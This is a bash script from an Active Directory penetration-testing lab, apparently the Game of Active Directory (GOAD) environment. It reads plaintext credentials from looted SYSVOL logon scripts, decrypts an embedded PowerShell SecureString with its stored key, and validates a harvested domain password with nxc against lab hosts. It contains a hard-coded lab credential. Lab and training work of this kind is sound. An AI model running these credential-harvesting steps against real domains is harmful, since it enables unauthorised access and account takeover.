#!/usr/bin/env bash
# 1. Show the plaintext creds in script.ps1 (classic GOAD lesson)
# 2. Decrypt the SecureString in secret.ps1 using the embedded key (offline)
# 3. Validate jeor.mormont creds against the domain

LOOT=/home/kali/Desktop/GOAD-DOC/4.6_domain-fun/_loot/sysvol/north.sevenkingdoms.local/scripts

echo "[*] Step 1: Plaintext creds in SYSVOL logon script"
echo "    File: $LOOT/script.ps1"
cat "$LOOT/script.ps1"

echo
echo "[*] Step 2: Decrypt SecureString in secret.ps1 (key + ciphertext in same file)"
pwsh -NoProfile -Command "
  \$keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, 55, 164, 28, 75, 132, 143, 71, 62, 191, 211, 61, 154, 61, 216, 91
  \$enc = '76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEAcgBFAEIAYQB2AEEAPQA9AHwAZQAwADgANAA2ADQAMABiADYANAAwADYANgA1ADcANgAxAGIAMQBhAGQANQBlAGYAYQBiADQAYQA2ADkAZgBlAGQAMQAzADAANQAyADUAMgAyADYANAA3ADAAZABiAGEAOAA0AGUAOQBkAGMAZABmAGEANAAyADkAZgAyADIAMwA='
  \$sec = ConvertTo-SecureString -String \$enc -Key \$keyData
  \$plain = [System.Net.NetworkCredential]::new('', \$sec).Password
  Write-Host \"    Decrypted secret: \$plain\"
"

echo
echo "[*] Step 3: Validate harvested cred (NORTH\\jeor.mormont:_L0ngCl@w_) with nxc"
nxc smb winterfell.north.sevenkingdoms.local castelblack.north.sevenkingdoms.local \
  -u jeor.mormont -p '_L0ngCl@w_' -d north.sevenkingdoms.local 2>&1 | grep -E "SMB.*Pwn|SMB.*\\+" | head -5
